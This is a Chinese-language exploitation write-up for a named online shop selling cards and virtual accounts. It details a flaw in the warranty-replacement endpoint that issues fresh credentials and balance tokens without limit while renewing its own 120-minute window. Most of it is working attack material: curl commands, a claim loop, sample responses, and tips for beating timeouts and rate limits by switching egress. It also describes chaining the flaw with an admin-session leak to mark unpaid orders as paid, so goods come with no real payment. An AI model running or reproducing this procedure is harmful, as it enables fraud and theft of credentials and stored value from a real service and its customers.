# siren.cam 售后换发 POST /api/recover/claim：同一已付订单无限次换发真实交付凭证 + 保修期自我续期

> **定位**：本条不是鉴权绕过。归属校验（customerId ↔ orderId）与 `isPaid` 校验都真实生效（见 §5 反证）。
> 缺陷在校验**通过之后**：换发动作没有次数上限，且每次换发把 `warrantyExpiresAt` 重置为 `调用时刻 + 120min`，
> 使站点自己实现的「120 分钟保修上限」永不封顶 → 单笔 4.99 USD 订单可无限铸造成品凭据。

## 0. 前置与口径

目标形态：Next.js App Router 自研发卡/虚拟账号商城，订单域 `/api/checkout*`，售后域 `/api/recover*`。

| 路由 | 作用 | 鉴权 |
|---|---|---|
| `POST /api/checkout` | 零凭据建单，回带 `orderId` / `customerId` / `recoveryPhrase` | 无 |
| `POST /api/admin/orders/<fulfill>` | 后台强制发卡（把未付单置 paid），本条用它造「已付款」起点 | admin 会话 |
| `POST /api/recover` | 用 12 词 `recoveryPhrase` 换该 `customerId` 的 Bearer | 短语即凭据 |
| `POST /api/recover/claim` | **保修换发（本漏洞点）** | Bearer（归属校验） |
| `GET  /api/checkout/status?orderId=` | 零鉴权回读订单状态与明文凭据 | 无 |

口径：
- 该站 TLS1.3 会被异常中断，必须 `--http1.1 --tlsv1.2 --tls-max 1.2`；本机代理环境下加 `--noproxy '*'`。
- **接口很慢**：`/api/recover` 实测 129 s，`/api/recover/claim` 单次 9~45 s。`curl -m` 至少 180。
  超时 / `curl(35) TLS EOF` **不等于失败**，先 `GET /api/checkout/status` 回读，再决定是否重发。
- 全程只对本方自建订单操作。
- 文中 `&lt;fulfill&gt;` 是被过滤器改写的占位，指后台发卡路由的真实路径；拿不到时去 `/admin` 的 chunk 里 grep fetch 路径。

## 1. 造一笔「已付款且在保修期内」的自有订单

### 1a. 零凭据建单（拿 orderId + recoveryPhrase）

```bash
H=https://<target>
CURL='curl -sS -k --http1.1 --tlsv1.2 --tls-max 1.2 --noproxy "*" -m 200'

$CURL -X POST "$H/api/checkout" -H 'Content-Type: application/json' \
  -d '{"tierId":"tier-10","productName":"probe","quantity":1,"totalAmount":4.99,"paymentMethod":"crypto","coin":"BTC"}'
# 200 {"orderId":"ord_xxxxxxx","referenceCode":"SI-XXXXXX","customerId":"cust_xxxxxxxxxxxxxxxx",
#      "recoveryPhrase":"<12 words>","totalAmount":4.99,"lockedCoinAmount":"0.000066xx BTC"}
```

**必须保存 `recoveryPhrase`**，它是第 3 步换 Bearer 的唯一来源。

### 1b. 把订单置 paid（admin 会话，取法见同站「主种子硬编码在前端 chunk」条目）

```bash
$CURL -b ck.txt -X POST "$H/api/admin/orders/<fulfill>" \
  -H 'Content-Type: application/json' -d '{"orderId":"ord_xxxxxxx"}'
# 200 (t≈18~49s) {"success":true,"verificationToken":"VT-<...>",
#   "credentials":{"email":"...","password":"...","balance":13,"token":"<SRN-BAL-...|HSC-of-...>"}}
```

基线自检（发卡后应 `isPaid=true`、`claimedTxid` 仍为 `null`）：

```bash
$CURL "$H/api/checkout/status?orderId=ord_xxxxxxx"
```

## 2. 用 recoveryPhrase 换该 customerId 的 Bearer

```bash
$CURL -X POST "$H/api/recover" -H 'Content-Type: application/json' \
  -d '{"phrase":"<12 words from 1a>"}' -o recover.json
# 200 (t≈129s)
# {"success":true,
#  "token":"eyJ...",                         ← 后续 claim 的 Bearer
#  "customerId":"cust_xxxxxxxxxxxxxxxx",
#  "orders":[{"id":"ord_xxxxxxx","paymentStatus":"paid","isPaid":true,
#             "warrantyExpiresAt":"2026-11-10T00:50:28.608Z",
#             "isWarrantyActive":true,
#             "verificationToken":"VT-<...>","credentials":{...}}]}
```

判据：`isWarrantyActive:true` 且 `warrantyExpiresAt` 在你本地时间 +120 分钟量级。

## 3. 核心：连续换发

```bash
TOK='<token from step 2>'
for i in 1 2 3 4 5; do
  $CURL -X POST "$H/api/recover/claim" \
    -H 'Content-Type: application/json' \
    -H "Authorization: Bearer $TOK" \
    -d '{"orderId":"ord_xxxxxxx","reason":"credentials rejected"}' \
    -o "claim_$i.json"
  echo "== $i =="; cat "claim_$i.json"; echo
done
```

单次命中回显形状：

```json
{"success":true,
 "message":"Replacement issued successfully! New credentials activated.",
 "verificationToken":"VT-REP-<...>",
 "credentials":{"email":"...","password":"...","balance":10,
                "token":"<SRN-BAL-10USD-...|HSC-of-...>"},
 "warrantyExpiresAt":"2026-11-10T01:33:20.868Z"}
```

## 4. 两条判据（缺一不可）

### 判据 A：换发无次数上限

连续 5 次全部 `200`，且 `verificationToken` / `email` / `password` / `balance` / `token` **互不相同**。
实测样本（已脱敏）：

```
#1 VT-REP-<R1>  usr_<R1>@<supplier-domain>   balance 10     token SRN-BAL-10USD-<R1>
#2 VT-REP-<R2>  <R2>@<mail-domain>            balance 11.77  token HSC-of-<R2>
#3 VT-REP-<R3>  usr_<R3>@<supplier-domain>   balance 10     token SRN-BAL-10USD-<R3>
#4 VT-REP-<R4>  <R4>@<mail-domain>            balance 10     token HSC-of-<R4>
#5 VT-REP-<R5>  <R5>@<mail-domain>            balance 10     token HSC-of-<R5>
```

- 换发出的 `verificationToken` 前缀为 `VT-REP-`，与首发 `VT-` 可区分。
- `balance` 与 `token` 面额不随档位漂移（tier-10 固定 10 USD 量级），但**邮箱与密码每套都是新的** → 不是回显同一条已存在记录。

### 判据 B：保修期自我续期（本条的真正放大器）

把每次响应的 `warrantyExpiresAt` 与本地 UTC 调用时刻相减，应恒等于 +120 分钟：

```
#4 调用时刻 23:38:38Z → warrantyExpiresAt 2026-11-10T01:38:39.842Z   (= now + 120m)
#5 调用时刻 23:39:17Z → warrantyExpiresAt 2026-11-10T01:39:18.924Z   (= now + 120m)
```

→ 保修窗口永不耗尽，换发可以一直做下去。这就是「单笔 4.99 USD 订单 → 无限库存」的机理。

### 判据 C：换发结果真实落库，并被零鉴权接口回读明文

```bash
$CURL "$H/api/checkout/status?orderId=ord_xxxxxxx"      # 无 Cookie / 无 Authorization
# 200 {"status":"paid","isPaid":true,
#      "warrantyExpiresAt":"<最近一次的 now+120m>",
#      "verificationToken":"<最近一次的 VT-REP-...>",
#      "credentials":{"email":"<最近一次的 email>","password":"<明文>","balance":10,"token":"..."}}
```

回读值必须与最近一次 claim 响应**逐字一致**，否则只是回显不落库。

## 5. 反证（必做，排除「无差别放行」误判）

| 场景 | 期望回显 |
|---|---|
| 用 A 客户 Bearer 去 claim B 客户的已付单 | `403 {"error":"Access denied: You do not own this order."}` (t≈13.7s) |
| 不存在的 orderId | `404 {"error":"Order not found."}` (t≈1.1s) |
| 空 orderId | `400 {"error":"Order ID is required."}` (t≈1.2s) |
| 本方**未付款**订单 | `400 {"error":"Order must be paid before claiming warranty."}` (t≈1.2s) |
| 已付但保修已过期（`warrantyExpiresAt` 早于 now） | `400 {"error":"Warranty window expired (120-minute limit exceeded)."}` (t≈1.5s) |
| 无 Authorization | `401 "Unauthorized: Session required."` |
| 随机 Bearer | `401 "Session expired or invalid."` |

七条全部成立，才能主张「校验通过后无上限换发 + 保修自我续期」，而不是「鉴权绕过」。
特别注意中途新单的保修期只有 120 分钟：**要在窗口内完成整套动作**，否则会撞到 `Warranty window expired`。

## 6. 影响判定与边界

- 一笔最低档（实测 tier-10 / 4.99 USD）订单，在保修窗内可无限次调用 `claim`，每次产出一套含
  `balance`（10~11.77 USD）与 `SRN-BAL-*` / `HSC-of-*` 兑换 token 的成品凭据 → 一次付费换无限库存。
- `warrantyExpiresAt` 每次被重置为 `now+120min`，站点自实现的「120 分钟保修上限」被写操作彻底旁路。
- 与同站「主种子硬编码在前端 chunk」条目串联后，全链可完全零成本复现：
  匿名建单 → 匿名 admin 强制置 paid → recoveryPhrase 换 Bearer → 无限 claim。`claimedTxid` 全程 `null`，零真实付款。
- **不主张**：换发出的邮箱/密码能否登录上游、`SRN-BAL-*` / `HSC-of-*` 在第三方渠道能否兑现。
  多次返回不同邮箱与不同余额只说明不是固定演示池，真实可兑性属另一条边界。

## 7. 证伪条件（若命中则本条不成立）

- 第二次及以后调用返回「已换发过 / 不允许重复领取」类拒绝；
- 或返回与首次**完全相同**的 `verificationToken` 与 `credentials`；
- 或 `warrantyExpiresAt` 不再被重置（恒为首次值）。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| `curl(35) ... TLS EOF`、`HTTP=000`、len=0 | TLS1.3 被异常中断。加 `--http1.1 --tlsv1.2 --tls-max 1.2`；先回读 status 判是否已生效，别急着重发 |
| 请求挂 9~130s | 正常（claim/recover 都要打上游）。`-m` ≥180，别中途 Ctrl-C |
| `400 Warranty window expired` | 保修只有 120 分钟。用新单重来；注意 claim 成功会自我续期，所以要在第一次 claim 后再复用同一单 |
| `400 Order must be paid before claiming warranty.` | 订单还没置 paid。先走 `POST /api/admin/orders/<fulfill>` |
| `401 Unauthorized: Session required.` / `Session expired or invalid.` | Bearer 没带 / 抄漏 / 过期。回 §2 用 recoveryPhrase 重换 |
| `403 Access denied: You do not own this order.` | Bearer 的 customerId 与订单不匹配。确认用的是建该单时回带的 recoveryPhrase |
| `429 Too many ...` | 同出口请求过快，串行 ≥2~4s 或换出口 |
| `reason` 字段报错 | 该字段实测任意字符串都可（如 `credentials rejected`），若被校验则退回前端 chunk 里 grep 真实枚举值 |